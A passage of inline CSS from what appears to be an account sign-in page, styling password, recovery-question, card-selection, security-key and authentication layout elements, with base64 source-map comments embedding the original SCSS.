xyXG5cclxuQG1lZGlhIChtaW4taGVpZ2h0OiA2NzBweCkge1xyXG4gICAgLmF1dGhIZWFkZXIge1xyXG4gICAgICAgIHBhZGRpbmctdG9wOiAxMjhweDtcclxuICAgIH1cclxuXHJcbiAgICAuaGVhZGVyIHtcclxuICAgICAgICBtYXJnaW4tYm90dG9tOiA0MHB4O1xyXG4gICAgfVxyXG59XHJcblxyXG4vKiBTcGVjaWFsIGJyZWFrIGZvciBhbHRlcm5hdGUgdGVtcGxhdGUgZGVzaWduICovXHJcbkBtZWRpYSAobWF4LXdpZHRoOiA5NjlweCkge1xyXG4gICAgLmNvbnRlbnQtYXJlYS1yaWdodC1hbHQge1xyXG4gICAgICAgIGRpc3BsYXk6IG5vbmU7XHJcbiAgICB9XHJcbiAgICAuY29udGVudC1hcmVhLWZyZWUtYWx0LCAuY29udGVudC1hcmVhLWZyZWUtM29mMy1hbHQsXHJcbiAgICAuY29udGVudC1hcmVhLWZyZWUtMm9mNS1hbHQsIC5jb250ZW50LWFyZWEtZnJlZS0yb2YzLWFsdCB7XHJcbiAgICAgICAgbWF4LXdpZHRoOiA0NDhweDtcclxuICAgIH1cclxufVxyXG5cclxuLyogbW9iaWxlIHNpemVzKi9cclxuQG1lZGlhIChtYXgtd2lkdGg6IDQ4MHB4KSB7XHJcbiAgICAuYXV0aEhlYWRlciB7XHJcbiAgICAgICAgcGFkZGluZy10b3A6IDEwcHg7XHJcbiAgICB9XHJcbiAgICAuaGVhZGVyID4gLmZsZXgtY2VudGVyIHtcclxuICAgICAgICBtYXJnaW4tbGVmdDogMjBweDtcclxuICAgICAgICBtYXJnaW4tYm90dG9tOiAxMHB4O1xyXG4gICAgfVxyXG4gICAgLmF1dGhIZWFkZXIgc3ZnIHtcclxuICAgICAgICBtYXgtd2lkdGg6IDExMXB4O1xyXG4gICAgfVxyXG4gICAgLmltYWdlLWljb24ge1xyXG4gICAgICAgIHBhZGRpbmctYm90dG9tOiAyNHB4O1xyXG4gICAgfVxyXG4gICAgLmhlYWRlciB7XHJcbiAgICAgICAgYm9yZGVyLWJvdHRvbTogMXB4IHNvbGlkICNjY2M7XHJcbiAgICAgICAgYmFja2dyb3VuZC1jb2xvcjogI2ZmZmZmZjtcclxuICAgIH1cclxuICAgIC5hdXRoTWFpbiB7XHJcbiAgICAgICAgd2lkdGg6IDEwMCU7XHJcbiAgICAgICAgcGFkZGluZy1sZWZ0OiAyMHB4O1xyXG4gICAgICAgIHBhZGRpbmctcmlnaHQ6IDIwcHg7XHJcbiAgICB9XHJcbiAgICAuYmFja2dyb3VuZC1pbWFnZS1ibHVycmVkLWhvbWUtYWx0IHtcclxuICAgICAgICBiYWNrZ3JvdW5kOiAjMzMzIHVybChcInN0eWxlcy9pbWFnZXMvc3VzLW1vYmlsZS1ob21lYmx1ZS5qcGdcIikgbm8tcmVwZWF0IHRvcCBjZW50ZXIgZml4ZWQ7XHJcbiAgICB9XHJcbiAgICAuYmFja2dyb3VuZC1pbWFnZS1mcmVlLWFsdCwgLmJhY2tncm91bmQtaW1hZ2UtZnJlZS0zb2YzLWFsdCxcclxuICAgIC5iYWNrZ3JvdW5kLWltYWdlLWZyZWUtMm9mNS1hbHQsIC5iYWNrZ3JvdW5kLWltYWdlLWZyZWUtMm9mMy1hbHQge1xyXG4gICAgICAgIGJhY2tncm91bmQ6ICNmZmZmZmY7XHJcbiAgICB9XHJcbiAgICAuYmFja2dyb3VuZC1pbWFnZS1ibHVycmVkLWRvYy1hbHQge1xyXG4gICAgICAgIGJhY2tncm91bmQ6ICMzMzMgdXJsKFwic3R5bGVzL2ltYWdlcy9zdXMtbW9iaWxlLW1hbmFnZS5qcGdcIikgbm8tcmVwZWF0IHRvcCBjZW50ZXIgZml4ZWQ7XHJcbiAgICB9XHJcbiAgICAuY29udGFpbmVyLWFsdCB7XHJcbiAgICAgICAgcGFkZGluZy1ib3R0b206IDA7XHJcbiAgICB9XHJcbiAgICAuY29udGFpbmVyLWFyZWEtYWx0IHtcclxuICAgICAgICBwYWRkaW5nOiAwO1xyXG4gICAgfVxyXG4gICAgLmNvbnRhaW5lci1hcmVhLWZyZWUtYWx0LCAuY29udGFpbmVyLWFyZWEtZnJlZS0zb2YzLWFsdCxcclxuICAgIC5jb250YWluZXItYXJlYS1mcmVlLTJvZjUtYWx0LCAuY29udGFpbmVyLWFyZWEtZnJlZS0yb2YzLWFsdCB7XHJcbiAgICAgICAgcGFkZGluZzogMHB4O1xyXG4gICAgfVxyXG4gICAgLmNvbnRhaW5lci1oZWFkZXItZnJlZS1hbHQsIC5jb250YWluZXItaGVhZGVyLWZyZWUtM29mMy1hbHQsXHJcbiAgICAuY29udGFpbmVyLWhlYWRlci1mcmVlLTJvZjUtYWx0LCAuY29udGFpbmVyLWhlYWRlci1mcmVlLTJvZjMtYWx0IHtcclxuICAgICAgICBtYXJnaW46IDI0cHg7XHJcbiAgICAgICAgaGVpZ2h0OiBhdXRvO1xyXG4gICAgfVxyXG4gICAgLmJhY2tncm91bmQtYmFuZHctYWx0IHtcclxuICAgICAgICBiYWNrZ3JvdW5kOiBsaW5lYXItZ3JhZGllbnQoYmxhY2sgODMlLCB3aGl0ZSAyMCUpO1xyXG4gICAgfVxyXG4gICAgLmxvZ28tZnJlZS1hbHQsIC5sb2dvLWZyZWUtM29mMy1hbHQsXHJcbiAgICAubG9nby1mcmVlLTJvZjUtYWx0LCAubG9nby1mcmVlLTJvZjMtYWx0IHtcclxuICAgICAgICB2aXNpYmlsaXR5OiB2aXNpYmxlO1xyXG4gICAgfVxyXG4gICAgLmNvbnRlbnQtYXJlYS1hbHQge1xyXG4gICAgICAgIG1pbi1oZWlnaHQ6IDQzMnB4O1xyXG4gICAgfVxyXG4gICAgLmNvbnRlbnQtYXJlYS1mcmVlLWFsdCwgLmNvbnRlbnQtYXJlYS1mcmVlLTNvZjMtYWx0LFxyXG4gICAgLmNvbnRlbnQtYXJlYS1mcmVlLTJvZjUtYWx0LCAuY29udGVudC1hcmVhLWZyZWUtMm9mMy1hbHQge1xyXG4gICAgICAgIGJveC1zaGFkb3c6IG5vbmU7XHJcbiAgICAgICAgYm9yZGVyLXRvcDogMXB4IHNvbGlkICNjY2M7XHJcbiAgICAgICAgaGVpZ2h0OiBhdXRvO1xyXG4gICAgfVxyXG4gICAgLmNvbnRlbnQtYXJlYS1pbm5lci1mcmVlLWFsdCwgLmNvbnRlbnQtYXJlYS1pbm5lci1mcmVlLTNvZjMtYWx0LFxyXG4gICAgLmNvbnRlbnQtYXJlYS1pbm5lci1mcmVlLTJvZjUtYWx0LCAuY29udGVudC1hcmVhLWlubmVyLWZyZWUtMm9mMy1hbHQge1xyXG4gICAgICAgIG1hcmdpbjogMTJweCAyNHB4IDQ4cHggMjRweDtcclxuICAgICAgICB3aWR0aDogYXV0bztcclxuICAgIH1cclxuICAgIC5jb250ZW50LWhlYWRlci1kZWZhdWx0LWFsdCwgLmNvbnRlbnQtaGVhZGVyLWJhbmR3LWFsdCxcclxuICAgIC5jb250ZW50LWhlYWRlci1ibHVycmVkLWhvbWUtYWx0LCAuY29udGVudC1oZWFkZXItYmx1cnJlZC1kb2MtYWx0IHtcclxuICAgICAgICBtYXgtd2lkdGg6IDMwNHB4O1xyXG4gICAgICAgIHBhZGRpbmc6IDI0cHggMHB4IDBweDtcclxuICAgIH1cclxuICAgIC5jb250ZW50LWhlYWRlci1mcmVlLWFsdCwgLmNvbnRlbnQtaGVhZGVyLWZyZWUtM29mMy1hbHQsXHJcbiAgICAuY29udGVudC1oZWFkZXItZnJlZS0yb2Y1LWFsdCwgLmNvbnRlbnQtaGVhZGVyLWZyZWUtMm9mMy1hbHQge1xyXG4gICAgICAgIG1heC13aWR0aDogMzA0cHg7XHJcbiAgICB9XHJcbiAgICAuY29ybmVyLWNvdW50LXRleHQtYWx0IHtcclxuICAgICAgICBtYXJnaW4tYm90dG9tOiAxMnB4O1xyXG4gICAgfVxyXG4gICAgLmNvbnRlbnQtYm9keS1hbHQge1xyXG4gICAgICAgIG1heC13aWR0aDogMzA0cHg7XHJcbiAgICB9XHJcbiAgICAuY29udGVudC1ib2R5LWZyZWUtYWx0LCAuY29udGVudC1ib2R5LWZyZWUtM29mMy1hbHQsXHJcbiAgICAuY29udGVudC1ib2R5LWZyZWUtMm9mNS1hbHQsIC5jb250ZW50LWJvZHktZnJlZS0yb2YzLWFsdCB7XHJcbiAgICAgICAgbWF4LXdpZHRoOiAzMjdweDtcclxuICAgIH1cclxufVxyXG4iXSwic291cmNlUm9vdCI6IiJ9 */
    </style>
    <style>
        .password-page-link {
            margin: 16px 0
        }

        .spaced-sub-sections>* {
            margin-top: 16px
        }

        .security-key-login-info {
            text-align: left
        }

        .security-key-login-info>div>div {
            width: 100%
        }

        .security-key-login-info-title {
            font-weight: bold
        }

        .security-key-login-info-section {
            display: flex;
            padding: 16px;
            cursor: pointer
        }

        .security-key-login-info-image-container {
            margin: 0 8px 0 0
        }

        .security-key-login-info-image-container>img {
            width: 85%
        }

        /*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIkM6XFxEOlxcV1xcQWNjb3VudFxcc3JjXFxBY2NvdW50LldlYlxcUmVhY3RBcHBcXHNyY1xcc3R5bGVzXFxwYXNzd29yZC5zY3NzIl0sIm5hbWVzIjpbXSwibWFwcGluZ3MiOiJBQUFBLG9CQUNJLGFBQUEsQ0FHSix1QkFDSSxlQUFBLENBR0oseUJBQ0ksZUFBQSxDQUdKLGlDQUNJLFVBQUEsQ0FHSiwrQkFDSSxnQkFBQSxDQUdKLGlDQUNJLFlBQUEsQ0FDQSxZQUFBLENBQ0EsY0FBQSxDQUdKLHlDQUNJLGdCQUFBLENBRUosNkNBQ0ksU0FBQSIsInNvdXJjZXNDb250ZW50IjpbIi5wYXNzd29yZC1wYWdlLWxpbmsge1xyXG4gICAgbWFyZ2luOiAxNnB4IDA7XHJcbn1cclxuXHJcbi5zcGFjZWQtc3ViLXNlY3Rpb25zID4gKiB7XHJcbiAgICBtYXJnaW4tdG9wOiAxNnB4O1xyXG59XHJcblxyXG4uc2VjdXJpdHkta2V5LWxvZ2luLWluZm8ge1xyXG4gICAgdGV4dC1hbGlnbjogbGVmdDtcclxufVxyXG5cclxuLnNlY3VyaXR5LWtleS1sb2dpbi1pbmZvID4gZGl2ID4gZGl2e1xyXG4gICAgd2lkdGg6IDEwMCU7XHJcbn1cclxuXHJcbi5zZWN1cml0eS1rZXktbG9naW4taW5mby10aXRsZSB7XHJcbiAgICBmb250LXdlaWdodDogYm9sZDtcclxufVxyXG5cclxuLnNlY3VyaXR5LWtleS1sb2dpbi1pbmZvLXNlY3Rpb24ge1xyXG4gICAgZGlzcGxheTogZmxleDtcclxuICAgIHBhZGRpbmc6IDE2cHg7XHJcbiAgICBjdXJzb3I6IHBvaW50ZXI7XHJcbn1cclxuXHJcbi5zZWN1cml0eS1rZXktbG9naW4taW5mby1pbWFnZS1jb250YWluZXIge1xyXG4gICAgbWFyZ2luOiAwIDhweCAwIDA7XHJcbn1cclxuLnNlY3VyaXR5LWtleS1sb2dpbi1pbmZvLWltYWdlLWNvbnRhaW5lciA+IGltZ3tcclxuICAgIHdpZHRoOiA4NSU7XHJcbn1cclxuIl0sInNvdXJjZVJvb3QiOiIifQ== */
    </style>
    <style>
        div.recovery-question {
            margin-top: 30px
        }

        .textbox-no-label {
            margin: .75em 0 0 0
        }

        .input-required-asterisk {
            color: #d13239;
            padding-left: 4px
        }

        .password-requirement-badge {
            margin: 0px 5px 4px 0px;
            display: inline-flex
        }

        .link-inline {
            display: inline;
            white-space: nowrap
        }

        /*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIkM6XFxEOlxcV1xcQWNjb3VudFxcc3JjXFxBY2NvdW50LldlYlxcUmVhY3RBcHBcXHNyY1xcc3R5bGVzXFxpbnZpdGUuc2NzcyJdLCJuYW1lcyI6W10sIm1hcHBpbmdzIjoiQUFBQSxzQkFDSSxlQUFBLENBR0osa0JBQ0ksa0JBQUEsQ0FHSix5QkFDSSxhQUFBLENBQ0EsZ0JBQUEsQ0FHSiw0QkFDSSxzQkFBQSxDQUNBLG1CQUFBLENBR0osYUFDSSxjQUFBLENBQ0Esa0JBQUEiLCJzb3VyY2VzQ29udGVudCI6WyJkaXYucmVjb3ZlcnktcXVlc3Rpb24ge1xyXG4gICAgbWFyZ2luLXRvcDogMzBweDtcclxufVxyXG5cclxuLnRleHRib3gtbm8tbGFiZWwge1xyXG4gICAgbWFyZ2luOiAwLjc1ZW0gMCAwIDA7XHJcbn1cclxuXHJcbi5pbnB1dC1yZXF1aXJlZC1hc3RlcmlzayB7XHJcbiAgICBjb2xvcjogI2QxMzIzOTtcclxuICAgIHBhZGRpbmctbGVmdDogNHB4O1xyXG59XHJcblxyXG4ucGFzc3dvcmQtcmVxdWlyZW1lbnQtYmFkZ2Uge1xyXG4gICAgbWFyZ2luOiAwcHggNXB4IDRweCAwcHg7XHJcbiAgICBkaXNwbGF5OiBpbmxpbmUtZmxleDtcclxufVxyXG5cclxuLmxpbmstaW5saW5lIHtcclxuICAgIGRpc3BsYXk6IGlubGluZTtcclxuICAgIHdoaXRlLXNwYWNlOiBub3dyYXA7XHJcbn1cclxuIl0sInNvdXJjZVJvb3QiOiIifQ== */
    </style>
    <style>
        .card-selection {
            list-style: none;
            padding: 0;
            margin-top: 24px
        }

        .card-selection li>div>div {
            width: 100%
        }

        .card-selection li>div {
            margin: 16px 0
        }

        .card {
            text-align: left;
            padding: 16px;
            width: 100%;
            background-color: rgba(0, 0, 0, 0);
            border-color: rgba(0, 0, 0, 0);
            font-family: "Maven Pro", "Helvetica Neue", "HelveticaNeue", Helvetica, Arial, sans-serif;
            font-size: 12px;
            letter-spacing: .66px;
            border-radius: 2px;
            border-style: solid;
            border-width: 1px;
            cursor: pointer
        }

        .card:focus {
            box-shadow: 0 0 3px 1px #4186ec, 0 0 0 1px #2c6ee1;
            outline: 0;
            border-color: #2c6ee1
        }

        .card>* {
            vertical-align: middle !important;
            display: inline-block
        }

        .card div.card-info {
            max-width: 276px;
            padding-left: 16px;
            font-size: 13px;
            line-height: 18px
        }

        .card div.card-info .title {
            font-weight: bold;
            color: #212121
        }

        .card div.card-info .subtitle {
            padding-top: 4px;
            color: #1e1e1e
        }

        .card div.card-info .disabled-text {
            color: #999
        }

        /*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIkM6XFxEOlxcV1xcQWNjb3VudFxcc3JjXFxBY2NvdW50LldlYlxcUmVhY3RBcHBcXHNyY1xcc3R5bGVzXFxjYXJkLXNlbGVjdGlvbi5zY3NzIl0sIm5hbWVzIjpbXSwibWFwcGluZ3MiOiJBQUFBLGdCQUNJLGVBQUEsQ0FDQSxTQUFBLENBQ0EsZUFBQSxDQUdKLDJCQUNJLFVBQUEsQ0FHSix1QkFDSSxhQUFBLENBR0osTUFDSSxlQUFBLENBQ0EsWUFBQSxDQUNBLFVBQUEsQ0FDQSw4QkFBQSxDQUNBLDBCQUFBLENBQ0EsbUZBQUEsQ0FDQSxjQUFBLENBQ0Esb0JBQUEsQ0FDQSxpQkFBQSxDQUNBLGtCQUFBLENBQ0EsZ0JBQUEsQ0FDQSxjQUFBLENBR0osWUFDSSxnREFBQSxDQUNBLFNBQUEsQ0FDQSxvQkFBQSxDQUdKLFFBQ0ksZ0NBQUEsQ0FDQSxvQkFBQSxDQUdKLG9CQUNJLGVBQUEsQ0FDQSxpQkFBQSxDQUNBLGNBQUEsQ0FDQSxnQkFBQSxDQUlBLDJCQUNJLGdCQUFBLENBQ0EsYUFBQSxDQUdKLDhCQUNJLGVBQUEsQ0FDQSxhQUFBLENBR0osbUNBQ0ksVUFBQSIsInNvdXJjZXNDb250ZW50IjpbIi5jYXJkLXNlbGVjdGlvbiB7XHJcbiAgICBsaXN0LXN0eWxlOiBub25lO1xyXG4gICAgcGFkZGluZzogMDtcclxuICAgIG1hcmdpbi10b3A6IDI0cHg7XHJcbn1cclxuXHJcbi5jYXJkLXNlbGVjdGlvbiBsaSA+IGRpdiA+IGRpdiB7XHJcbiAgICB3aWR0aDogMTAwJTtcclxufVxyXG5cclxuLmNhcmQtc2VsZWN0aW9uIGxpID4gZGl2IHtcclxuICAgIG1hcmdpbjogMTZweCAwO1xyXG59XHJcblxyXG4uY2FyZCB7XHJcbiAgICB0ZXh0LWFsaWduOiBsZWZ0O1xyXG4gICAgcGFkZGluZzogMTZweDtcclxuICAgIHdpZHRoOiAxMDAlO1xyXG4gICAgYmFja2dyb3VuZC1jb2xvcjogdHJhbnNwYXJlbnQ7XHJcbiAgICBib3JkZXItY29sb3I6IHRyYW5zcGFyZW50O1xyXG4gICAgZm9udC1mYW1pbHk6IFwiTWF2ZW4gUHJvXCIsIFwiSGVsdmV0aWNhIE5ldWVcIiwgXCJIZWx2ZXRpY2FOZXVlXCIsIEhlbHZldGljYSwgQXJpYWwsIHNhbnMtc2VyaWY7XHJcbiAgICBmb250LXNpemU6IDEycHg7XHJcbiAgICBsZXR0ZXItc3BhY2luZzogMC42NnB4O1xyXG4gICAgYm9yZGVyLXJhZGl1czogMnB4O1xyXG4gICAgYm9yZGVyLXN0eWxlOiBzb2xpZDtcclxuICAgIGJvcmRlci13aWR0aDogMXB4O1xyXG4gICAgY3Vyc29yOiBwb2ludGVyO1xyXG59XHJcblxyXG4uY2FyZDpmb2N1cyB7XHJcbiAgICBib3gtc2hhZG93OiAwIDAgM3B4IDFweCAjNDE4NmVjLCAwIDAgMCAxcHggIzJjNmVlMTtcclxuICAgIG91dGxpbmU6IDA7XHJcbiAgICBib3JkZXItY29sb3I6ICMyYzZlZTE7XHJcbn1cclxuXHJcbi5jYXJkID4gKiB7XHJcbiAgICB2ZXJ0aWNhbC1hbGlnbjogbWlkZGxlICFpbXBvcnRhbnQ7IC8vIG5lZWRlZCB0byBhbGlnbiBjYXJkXHJcbiAgICBkaXNwbGF5OmlubGluZS1ibG9jazsgICAgXHJcbn1cclxuXHJcbi5jYXJkIGRpdi5jYXJkLWluZm8ge1xyXG4gICAgbWF4LXdpZHRoOiAyNzZweDtcclxuICAgIHBhZGRpbmctbGVmdDogMTZweDtcclxuICAgIGZvbnQtc2l6ZTogMTNweDtcclxuICAgIGxpbmUtaGVpZ2h0OiAxOHB4O1xyXG59XHJcblxyXG4uY2FyZCBkaXYuY2FyZC1pbmZvIHtcclxuICAgIC50aXRsZSB7XHJcbiAgICAgICAgZm9udC13ZWlnaHQ6IGJvbGQ7XHJcbiAgICAgICAgY29sb3I6IHJnYigzMywzMywzMyk7XHJcbiAgICB9XHJcblxyXG4gICAgLnN1YnRpdGxlIHtcclxuICAgICAgICBwYWRkaW5nLXRvcDogNHB4O1xyXG4gICAgICAgIGNvbG9yOiByZ2IoMzAsMzAsMzApO1xyXG4gICAgfVxyXG5cclxuICAgIC5kaXNhYmxlZC10ZXh0e1xyXG4gICAgICAgIGNvbG9yOiAjOTk5OTk5O1xyXG4gICAgfVxyXG59XHJcbiJdLCJzb3VyY2VSb290IjoiIn0= */
    </style>
    <style>
        .verify-key-spinner {
            width: max-content;
            margin: auto
        }

        /*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIkM6XFxEOlxcV1xcQWNjb3VudFxcc3JjXFxBY2NvdW50LldlYlxcUmVhY3RBcHBcXHNyY1xcc3R5bGVzXFxzZWN1cml0eS1rZXkuc2NzcyJdLCJuYW1lcyI6W10sIm1hcHBpbmdzIjoiQUFBQSxvQkFDSSxpQkFBQSxDQUNBLFdBQUEiLCJzb3VyY2VzQ29udGVudCI6WyIudmVyaWZ5LWtleS1zcGlubmVyIHtcclxuICAgIHdpZHRoOiBtYXgtY29udGVudDtcclxuICAgIG1hcmdpbjogYXV0bztcclxufVxyXG4iXSwic291cmNlUm9vdCI6IiJ9 */
    </style>
    <style>
        .ink-authentication {
            display: flex;
            flex-direction: column;
            min-height: 100%
        }

        .ink-footer {
            flex-shrink: 0
        }

        .ink-header {
            position: sticky;
            top: 0;
            height: 64px
        }

        .ink-body {
            background-color: #f7f6f7;
            overflow-y: auto;
            flex: 1 0 auto
        }

        .ink-auth-main {
            padding: 4rem 0;
            background-color: #fff;
            border: 1px solid rgba(25, 24, 35, .1490196078);
            border-radius: .25rem
        }

        @media(max-width: 1039px) {
            .ink-body {
                background-color: #fff
            }

            .ink-auth-main {
                border: unset;
                border-radius: unset;
                padding: unset;
                padding: 1.5rem 2rem
            }
        }

        @media(min-width: 600px) {
            .ink-body {
                display: flex;
                flex-direction: column;
                align-items: center
            }
        }

        @media(min-width: 600px)and (max-width: 1039px) {
            .ink-auth-main {
                padding: 4rem 0;
                width: 60%
            }
        }

        @media(min-width: 1040px) {
            .ink-body {
                justify-content: center
            }
        }

        @media(min-width: 600px) {
            .ink-body {
                display: flex;
                flex-direction: column;
                align-items: center
            }
        }

        .ink-page-title {
            margin-bottom: 1rem
        }

        .ink-page-title-prompt {
            margin-bottom: .5rem
        }

        .ink-image-icon {
            display: flex;
            justify-content: center;
            padding-bottom: 2rem;
            height: 7rem
        }

        .ink-form-unit {
            margin-top: 1.5rem
        }

        .ink-form-unit:first-child {
            margin-top: 2rem
        }

        .ink-form-subunit {
            margin-top: .5rem
        }

        .ink-primary-button {
            margin-top: 2rem
        }

        .ink-secondary-button {
            margin-top: 1rem
        }

        .ink-text-center {
            text-align: center
        }

        /*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIkM6XFxEOlxcV1xcQWNjb3VudFxcc3JjXFxBY2NvdW50LldlYlxcUmVhY3RBcHBcXHNyY1xcc3R5bGVzXFxhcHAtaW5rLnNjc3MiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBRUEsb0JBQ0ksWUFBQSxDQUNBLHFCQUFBLENBQ0EsZUFBQSxDQUdKLFlBQ0ksYUFBQSxDQUdKLFlBQ0ksZUFBQSxDQUNBLEtBQUEsQ0FDQSxXQUFBLENBR0osVUFDSSx3QkFBQSxDQUNBLGVBQUEsQ0FDQSxhQUFBLENBR0osZUFDSSxjQUFBLENBQ0EscUJBQUEsQ0FDQSwyQ0FBQSxDQUNBLG9CQUFBLENBR0osMEJBQ0ksVUFDSSxxQkFBQSxDQUdKLGVBQ0ksWUFBQSxDQUNBLG1CQUFBLENBQ0EsYUFBQSxDQUNBLG1CQUFBLENBQUEsQ0FJUix5QkFDSSxVQUNJLFlBQUEsQ0FDQSxxQkFBQSxDQUNBLGtCQUFBLENBQUEsQ0FJUixnREFDSSxlQUNJLGNBQUEsQ0FDQSxTQUFBLENBQUEsQ0FJUiwwQkFDSSxVQUNJLHNCQUFBLENBQUEsQ0FJUix5QkFDSSxVQUNJLFlBQUEsQ0FDQSxxQkFBQSxDQUNBLGtCQUFBLENBQUEsQ0FJUixnQkFDSSxrQkFBQSxDQUdKLHVCQUNJLG1CQUFBLENBR0osZ0JBQ0ksWUFBQSxDQUNBLHNCQUFBLENBQ0EsbUJBQUEsQ0FDQSxXQUFBLENBR0osZUFDSSxpQkFBQSxDQUdKLDJCQUNJLGVBQUEsQ0FHSixrQkFDSSxnQkFBQSxDQUdKLG9CQUNJLGVBQUEsQ0FFSixzQkFDSSxlQUFBLENBR0osaUJBQ0ksaUJBQUEiLCJzb3VyY2VzQ29udGVudCI6WyIvLyBzaXplcyBjYWxjdWxhdGVkIGluIGVtIHVzaW5nIGEgZGVmYXVsdCBwaXhlbCBzaXplIG9mIDE2XHJcblxyXG4uaW5rLWF1dGhlbnRpY2F0aW9uIHtcclxuICAgIGRpc3BsYXk6IGZsZXg7XHJcbiAgICBmbGV4LWRpcmVjdGlvbjogY29sdW1uO1xyXG4gICAgbWluLWhlaWdodDogMTAwJTtcclxufVxyXG5cclxuLmluay1mb290ZXIge1xyXG4gICAgZmxleC1zaHJpbms6IDA7XHJcbn1cclxuXHJcbi5pbmstaGVhZGVyIHtcclxuICAgIHBvc2l0aW9uOiBzdGlja3k7XHJcbiAgICB0b3A6IDA7XHJcbiAgICBoZWlnaHQ6IDY0cHg7XHJcbn1cclxuXHJcbi5pbmstYm9keSB7XHJcbiAgICBiYWNrZ3JvdW5kLWNvbG9yOiAjRjdGNkY3O1xyXG4gICAgb3ZlcmZsb3cteTogYXV0bztcclxuICAgIGZsZXg6IDEgMCBhdXRvO1xyXG59XHJcblxyXG4uaW5rLWF1dGgtbWFpbntcclxuICAgIHBhZGRpbmc6IDRyZW0gMDtcclxuICAgIGJhY2tncm91bmQtY29sb3I6IHdoaXRlO1xyXG4gICAgYm9yZGVyOiAxcHggc29saWQgIzE5MTgyMzI2O1xyXG4gICAgYm9yZGVyLXJhZGl1czogMC4yNXJlbTtcclxufVxyXG5cclxuQG1lZGlhIChtYXgtd2lkdGg6IDEwMzlweCkge1xyXG4gICAgLmluay1ib2R5IHtcclxuICAgICAgICBiYWNrZ3JvdW5kLWNvbG9yOiB3aGl0ZTtcclxuICAgIH1cclxuXHJcbiAgICAuaW5rLWF1dGgtbWFpbntcclxuICAgICAgICBib3JkZXI6IHVuc2V0O1xyXG4gICAgICAgIGJvcmRlci1yYWRpdXM6IHVuc2V0O1xyXG4gICAgICAgIHBhZGRpbmc6IHVuc2V0O1xyXG4gICAgICAgIHBhZGRpbmc6IDEuNXJlbSAycmVtO1xyXG4gICAgfVxyXG59XHJcblxyXG5AbWVkaWEgKG1pbi13aWR0aDogNjAwcHgpIHsgXHJcbiAgICAuaW5rLWJvZHkge1xyXG4gICAgICAgIGRpc3BsYXk6ZmxleDtcclxuICAgICAgICBmbGV4LWRpcmVjdGlvbjogY29sdW1uO1xyXG4gICAgICAgIGFsaWduLWl0ZW1zOiBjZW50ZXI7XHJcbiAgICB9XHJcbn1cclxuXHJcbkBtZWRpYSAobWluLXdpZHRoOiA2MDBweCkgYW5kIChtYXgtd2lkdGg6IDEwMzlweCkge1xyXG4gICAgLmluay1hdXRoLW1haW4ge1xyXG4gICAgICAgIHBhZGRpbmc6IDRyZW0gMDtcclxuICAgICAgICB3aWR0aDogNjAlO1xyXG4gICAgfVxyXG59XHJcblxyXG5AbWVkaWEgKG1pbi13aWR0aDogMTA0MHB4KSB7IFxyXG4gICAgLmluay1ib2R5IHtcclxuICAgICAgICBqdXN0aWZ5LWNvbnRlbnQ6IGNlbnRlcjtcclxuICAgIH1cclxufVxyXG5cclxuQG1lZGlhIChtaW4td2lkdGg6IDYwMHB4KSB7IFxyXG4gICAgLmluay1ib2R5IHtcclxuICAgICAgICBkaXNwbGF5OmZsZXg7XHJcbiAgICAgICAgZmxleC1kaXJlY3Rpb246IGNvbHVtbjtcclxuICAgICAgICBhbGlnbi1pdGVtczogY2VudGVyO1xyXG4gICAgfVxyXG59XHJcblxyXG4uaW5rLXBhZ2UtdGl0bGUge1xyXG4gICAgbWFyZ2luLWJvdHRvbTogMXJlbTtcclxufVxyXG5cclxuLmluay1wYWdlLXRpdGxlLXByb21wdCB7XHJcbiAgICBtYXJnaW4tYm90dG9tOiAwLjVyZW07XHJcbn1cclxuXHJcbi5pbmstaW1hZ2UtaWNvbiB7XHJcbiAgICBkaXNwbGF5OiBmbGV4O1xyXG4gICAganVzdGlmeS1jb250ZW50OiBjZW50ZXI7XHJcbiAgICBwYWRkaW5nLWJvdHRvbTogMnJlbTtcclxuICAgIGhlaWdodDogN3JlbTtcclxufVxyXG5cclxuLmluay1mb3JtLXVuaXQge1xyXG4gICAgbWFyZ2luLXRvcDogMS41cmVtO1xyXG59XHJcblxyXG4uaW5rLWZvcm0tdW5pdDpmaXJzdC1jaGlsZCB7XHJcbiAgICBtYXJnaW4tdG9wOiAycmVtO1xyXG59XHJcblxyXG4uaW5rLWZvcm0tc3VidW5pdCB7XHJcbiAgICBtYXJnaW4tdG9wOiAwLjVyZW07XHJcbn1cclxuXHJcbi5pbmstcHJpbWFyeS1idXR0b24ge1xyXG4gICAgbWFyZ2luLXRvcDogMnJlbTtcclxufVxyXG4uaW5rLXNlY29uZGFyeS1idXR0b24ge1xyXG4gICAgbWFyZ2luLXRvcDogMXJlbTtcclxufVxyXG5cclxuLmluay10ZXh0LWNlbnRlciB7XHJcbiAgICB0ZXh0LWFsaWduOiBjZW50ZXI7XHJcbn1cclxuIl0sInNvdXJjZVJvb3QiOiIifQ== */
    </style>
    <style>
        p.ink-email-subtext {
            margin-top: 0;
            margin-bottom: 0
        }

        .ink-link {
            margin-top: 1rem;
            line-height: 1.5rem
        }

        .alternate-login-section {
            padding-bottom: 2rem;
            border-bottom: 1px solid rgba(25, 24, 35, .15)
        }

        .ink-change-user-arrow {
            display: flex;
            padding-right: .625rem
        }

        .ink-change-user-button {
            display: inline-flex;
            align-items: center
        }

        .ink-user-email {
            overflow-wrap: anywhere
        }

        .ink-pointer-cursor {
            cursor: pointer
        }

        .ink-visually-hidden-except-sr {
            position: absolute !important;
            width: 1px !important;
            height: 1px !important;
            overflow: hidden !important;
            clip: rect(0, 0, 0, 0) !important
        }

